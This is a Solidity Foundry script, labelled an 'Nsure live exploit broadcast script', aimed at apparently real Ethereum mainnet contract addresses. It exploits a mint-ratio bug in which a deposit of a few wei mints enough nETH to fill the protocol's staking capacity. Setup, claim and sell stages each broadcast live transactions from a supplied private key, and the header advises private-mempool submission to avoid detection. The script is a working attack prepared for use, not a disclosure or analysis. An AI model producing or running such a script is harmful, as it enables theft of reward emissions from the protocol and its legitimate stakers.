// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function envString(string calldata name) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function prank(address sender) external;
    function deal(address who, uint256 newBalance) external;
    function roll(uint256 newHeight) external;
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface ICapitalConverter is IERC20 {
    function totalSupply() external view returns (uint256);
    function smartBalance() external view returns (uint256);
    function maxConvert() external view returns (uint256);
    function paused() external view returns (bool);
    function convert(uint256 amount) external payable;
    function exit(uint256 value) external;
}

interface ICapitalStake {
    function poolInfo(uint256) external view returns (uint256, address, uint256, uint256, uint256, uint256);
    function capacityMax(uint256) external view returns (uint256);
    function userCapacityMax(uint256) external view returns (uint256);
    function deposit(uint256 pid, uint256 amount) external;
    function claim(uint256 pid) external;
    function pendingNsure(uint256 pid, address user) external view returns (uint256);
    function userInfo(uint256 pid, address user) external view returns (uint256, uint256, uint256, uint256, uint256);
    function paused() external view returns (bool);
    function canDeposit() external view returns (bool);
}

interface IUniswapV2Router {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory amounts);
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory amounts);
}

/// EX-59 Nsure live exploit broadcast script (Ethereum mainnet, chain id 1).
///
/// Bug: CapitalConverter.calculateMintAmount mints nETH = deposit * totalSupply / oldBalance.
/// With smartBalance=2440 wei and totalSupply=99,327.07 nETH, 17 wei mints >= the
/// 682.642290828713010419 nETH remaining CapitalStake capacity. Staking that nETH
/// captures 0.68264229% of 1.8 NSURE/block emissions (32,291.71 NSURE / 1 year).
/// Verdict: GO maturity_gated (365-day reward accrual; 17 wei principal; gas ~$0.09).
///
/// Stages via STAGE env: setup | claim | sell.
/// Env: STAGE (setup default), ATTACKER_ADDRESS (optional for dry-run; derived from PK in broadcast),
///      PRIVATE_KEY (broadcast only), DRY_RUN (default 1), SLIPPAGE_BPS (default 100), YEAR_BLOCKS (dry-run claim sim default 2628000).
/// No secrets are stored here. Never broadcast from a public mempool; use Flashbots Protect/MEV Blocker.
contract EX59Nsure {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant NSURE = 0x20945cA1df56D237fD40036d47E866C7DcCD2114;
    address constant CONVERTER = 0xa6b658Ce4b1CDb4E7d8f97dFFB549B8688CAFb84;
    address constant CAPITAL_STAKE = 0xB98eD9800fCD2982d26Cf0E4a6B53C96bbeff6A6;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    event StageInfo(string stage, uint256 value1, uint256 value2);

    function run() external {
        string memory stage = vm.envString("STAGE");
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address user = vm.envOr("ATTACKER_ADDRESS", address(0));
        if (user == address(0) && pk != 0) user = vm.addr(pk);
        require(user != address(0), "ATTACKER_ADDRESS or PRIVATE_KEY required");

        if (keccak256(bytes(stage)) == keccak256(bytes("setup"))) {
            _setup(user, pk, dryRun);
        } else if (keccak256(bytes(stage)) == keccak256(bytes("claim"))) {
            _claim(user, pk, dryRun);
        } else if (keccak256(bytes(stage)) == keccak256(bytes("sell"))) {
            _sell(user, pk, dryRun);
        } else {
            revert("unknown STAGE");
        }
    }

    function _setup(address user, uint256 pk, bool dryRun) internal {
        ICapitalConverter conv = ICapitalConverter(CONVERTER);
        require(!conv.paused(), "converter paused");
        ICapitalStake cs = ICapitalStake(CAPITAL_STAKE);
        require(!cs.paused() && cs.canDeposit(), "staking paused/disabled");
        (uint256 poolAmt,,,,,) = cs.poolInfo(0);
        uint256 cap = cs.capacityMax(0);
        require(cap > poolAmt, "capacity already full");
        uint256 remaining = cap - poolAmt;
        require(remaining <= cs.userCapacityMax(0), "remaining exceeds user capacity");
        uint256 supply = conv.totalSupply();
        uint256 oldBal = conv.smartBalance();
        require(supply > 0 && oldBal > 0, "bad converter state");
        // smartBalance() inside convert includes msg.value; initialBalance = oldBal.
        uint256 depositWei = _ceilDiv(remaining * oldBal, supply);
        if (depositWei == 0) depositWei = 1;
        require(depositWei <= conv.maxConvert(), "deposit over maxConvert");
        uint256 minted = depositWei * supply / oldBal;
        require(minted >= remaining, "computed deposit mints insufficient nETH");
        emit StageInfo("setup_plan", depositWei, minted);

        if (dryRun) {
            require(pk == 0, "DRY_RUN=1: do not supply PRIVATE_KEY");
            vm.deal(user, 1 ether);
            vm.prank(user);
            conv.convert{value: depositWei}(depositWei);
            require(conv.balanceOf(user) >= remaining, "dry-run mint short");
            vm.prank(user);
            IERC20(CONVERTER).approve(CAPITAL_STAKE, remaining);
            vm.prank(user);
            cs.deposit(0, remaining);
            (uint256 uAmt,,,,) = cs.userInfo(0, user);
            require(uAmt == remaining, "dry-run deposit mismatch");
            emit StageInfo("setup_dryrun_ok", depositWei, uAmt);
        } else {
            require(pk != 0, "PRIVATE_KEY required for broadcast");
            vm.startBroadcast(pk);
            conv.convert{value: depositWei}(depositWei);
            IERC20(CONVERTER).approve(CAPITAL_STAKE, remaining);
            cs.deposit(0, remaining);
            vm.stopBroadcast();
            emit StageInfo("setup_broadcast_sent", depositWei, remaining);
        }
    }

    function _claim(address user, uint256 pk, bool dryRun) internal {
        ICapitalStake cs = ICapitalStake(CAPITAL_STAKE);
        require(!cs.paused(), "staking paused");
        (uint256 uAmt,,,,) = cs.userInfo(0, user);
        if (uAmt == 0) {
            emit StageInfo("claim_no_position_skip", 0, 0);
            return;
        }
        if (dryRun) {
            require(pk == 0, "DRY_RUN=1: do not supply PRIVATE_KEY");
            uint256 blocks = vm.envOr("YEAR_BLOCKS", uint256(2_628_000));
            vm.roll(block.number + blocks);
            uint256 beforeBal = IERC20(NSURE).balanceOf(user);
            vm.prank(user);
            cs.claim(0);
            uint256 gained = IERC20(NSURE).balanceOf(user) - beforeBal;
            require(gained > 0, "dry-run claim yielded 0");
            emit StageInfo("claim_dryrun_ok", blocks, gained);
        } else {
            require(pk != 0, "PRIVATE_KEY required for broadcast");
            vm.startBroadcast(pk);
            cs.claim(0);
            vm.stopBroadcast();
            emit StageInfo("claim_broadcast_sent", uAmt, 0);
        }
    }

    function _sell(address user, uint256 pk, bool dryRun) internal {
        uint256 bal = IERC20(NSURE).balanceOf(user);
        if (bal == 0) {
            emit StageInfo("sell_no_balance_skip", 0, 0);
            return;
        }
        address[] memory path = new address[](2);
        path[0] = NSURE;
        path[1] = WETH;
        uint256[] memory outs = IUniswapV2Router(ROUTER).getAmountsOut(bal, path);
        uint256 slippageBps = vm.envOr("SLIPPAGE_BPS", uint256(100));
        require(slippageBps <= 5000, "slippage too high");
        uint256 minOut = outs[1] * (10_000 - slippageBps) / 10_000;
        emit StageInfo("sell_plan", bal, minOut);
        if (dryRun) {
            require(pk == 0, "DRY_RUN=1: do not supply PRIVATE_KEY");
            vm.prank(user);
            IERC20(NSURE).approve(ROUTER, bal);
            vm.prank(user);
            IUniswapV2Router(ROUTER).swapExactTokensForETH(bal, minOut, path, user, block.timestamp + 600);
            emit StageInfo("sell_dryrun_ok", bal, 0);
            return;
        }
        require(pk != 0, "PRIVATE_KEY required for broadcast");
        vm.startBroadcast(pk);
        IERC20(NSURE).approve(ROUTER, bal);
        IUniswapV2Router(ROUTER).swapExactTokensForETH(bal, minOut, path, user, block.timestamp + 600);
        vm.stopBroadcast();
        emit StageInfo("sell_broadcast_sent", bal, minOut);
    }

    function _ceilDiv(uint256 a, uint256 b) internal pure returns (uint256) {
        return a == 0 ? 0 : (a - 1) / b + 1;
    }
}
